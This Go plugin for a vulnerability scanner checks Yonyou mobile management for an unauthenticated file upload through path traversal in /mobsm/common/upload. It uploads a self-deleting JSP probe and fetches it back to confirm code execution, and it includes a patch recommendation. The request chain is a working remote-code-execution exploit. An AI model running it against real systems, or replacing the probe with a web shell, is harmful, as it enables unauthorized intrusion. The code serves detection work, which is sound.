//go:build ignore

// @meta:Name=用友移动系统管理 common/upload 任意文件上传（uploadComponent 路径）
// @meta:Level=critical
// @meta:Description=用友移动系统管理平台 /mobsm/common/upload 接口的 category 参数可指定 ../hotwebs/mobsm/uploadComponent 落盘目录，未认证即可上传 JSP 文件，上传响应 JSON 中会返回落盘后的 path 字段。
// @meta:Description+=本 POC 上传内容为回显 111*111=12321 计算结果并自删除的 JSP 探针，从响应 JSON 的 path 字段提取实际落盘路径后回读验证；判定依据为回读响应中出现 12321（证明 JSP 被解析执行）。
// @meta:Solution=升级到官方修复版本；对 category 参数做白名单校验（禁止 ../ 路径），限制 hotwebs 目录脚本解析权限，未认证请求禁止调用上传接口。
// @meta:Lang=java
// @meta:Tags=fileupload,rce
// @meta:Confidence=85
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=Yonyou Mobile Management common/upload Arbitrary File Upload (uploadComponent path)
// @meta:Description.en=The /mobsm/common/upload endpoint of Yonyou mobile management accepts ../ traversal in the category parameter to drop a JSP file under hotwebs/mobsm/uploadComponent; the JSON response reveals the written path. This POC uploads a self-deleting JSP probe printing 111*111 and verifies execution by reading back the printed result 12321.
// @meta:Solution.en=Apply the vendor patch; whitelist the category parameter, block path traversal, and disable script execution under hotwebs.

package main

import (
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	fname := scan.ToLower(scan.RandAlpha(10))

	// 步骤1：上传自删除 JSP 探针（回显 111*111 计算结果）
	b := "tsconv" + scan.RandAlpha(12)
	jsp := "<%out.print(111 * 111);new java.io.File(application.getRealPath(request.getServletPath())).delete();%>"
	body := "--" + b + "\r\n" +
		"Content-Disposition: form-data; name=\"file\"; filename=\"" + fname + ".jsp\"\r\n" +
		"Content-Type: text/plain\r\n\r\n" +
		jsp + "\r\n" +
		"--" + b + "--\r\n"
	resp := scan.HTTP("POST", base+"/mobsm/common/upload?category=../hotwebs/mobsm/uploadComponent", map[string]string{
		"Content-Type": "multipart/form-data; boundary=" + b,
	}, body)
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}

	// 响应需同时包含 file 与 path 字段（结构化判定）
	if !scan.Contains(resp.Body, "file") || !scan.Contains(resp.Body, "path") {
		return
	}

	// 步骤2：从响应 JSON 的 path 字段提取实际落盘路径
	p := scan.RegexExtract(resp.Body, `"path":"/\.\./hotwebs([^"]+)"`)
	if p == "" {
		return
	}

	// 步骤3：回读验证 JSP 执行（%2e%2e 保持遍历形态由服务端还原）
	url3 := base + "/%2e%2e/hotwebs" + p
	resp3 := scan.HTTP("GET", url3, nil, "")
	if resp3.Error != "" || resp3.StatusCode == 0 {
		return
	}

	if resp3.StatusCode == 200 && scan.Contains(resp3.Body, "12321") {
		scan.Report(scan.VulnFinding{
			Name:     "用友移动系统管理 common/upload 任意文件上传（uploadComponent 路径）",
			Detail:   "category 参数允许 ../ 目录遍历，未认证上传的 JSP 文件落盘到 hotwebs/mobsm/uploadComponent 并被解析执行，导致远程代码执行（探针已自删除）",
			Evidence: "上传响应 path=/../hotwebs" + p + "，回读命中 12321（111*111 执行结果）",
			Level:    "critical",
			URL:      url3,
		})
	}
}
